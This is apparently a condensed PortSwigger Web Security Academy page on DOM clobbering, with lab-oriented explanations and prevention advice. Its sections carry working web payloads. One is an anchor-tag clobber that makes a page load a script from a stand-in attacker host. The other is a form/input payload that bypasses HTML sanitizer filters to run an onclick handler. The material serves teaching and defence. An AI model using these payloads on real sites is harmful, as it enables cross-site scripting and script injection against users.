# DOM clobbering | PortSwigger

Source URL: https://portswigger.net/web-security/dom-based/dom-clobbering
Scraped: 2026-12-24

---

DOM clobbering: inject HTML to manipulate the DOM and change JS behavior. Useful when XSS is NOT possible but you control some HTML where `id`/`name` attributes are allowed by the HTML filter. You "clobber" a global variable/object property, overwriting it with a DOM node or HTML collection. Named elements (e.g. `submit`) can even interfere with a form's `submit()`.

## Exploit
Common vulnerable pattern: `var someObject = window.someObject || {};`
```
window.onload = function(){
  let someObject = window.someObject || {};
  let script = document.createElement('script');
  script.src = someObject.url;
  document.body.appendChild(script);
};
```
Clobber with two same-id anchors (grouped into a DOM collection), the second carrying name=url + href:
```
<a id=someObject><a id=someObject name=url href=//malicious-website.com/evil.js>
```
-> someObject.url points to the attacker script. (Lab: EXPERT - exploiting DOM clobbering to enable XSS.)

## attributes clobbering (bypass HTML filters)
Clobber the `attributes` property of a whitelisted element so a filter that loops `element.attributes` reads a clobbered node (undefined length) and skips removal:
```
<form onclick=alert(1)><input id=attributes>Click me
```
(Lab: EXPERT - clobbering DOM attributes to bypass HTML filters.)

## Prevention
Check objects/functions are what you expect (e.g. attributes is a NamedNodeMap, not a clobbered node); avoid `global || {}` patterns; use a hardened library like DOMPurify that accounts for clobbering.
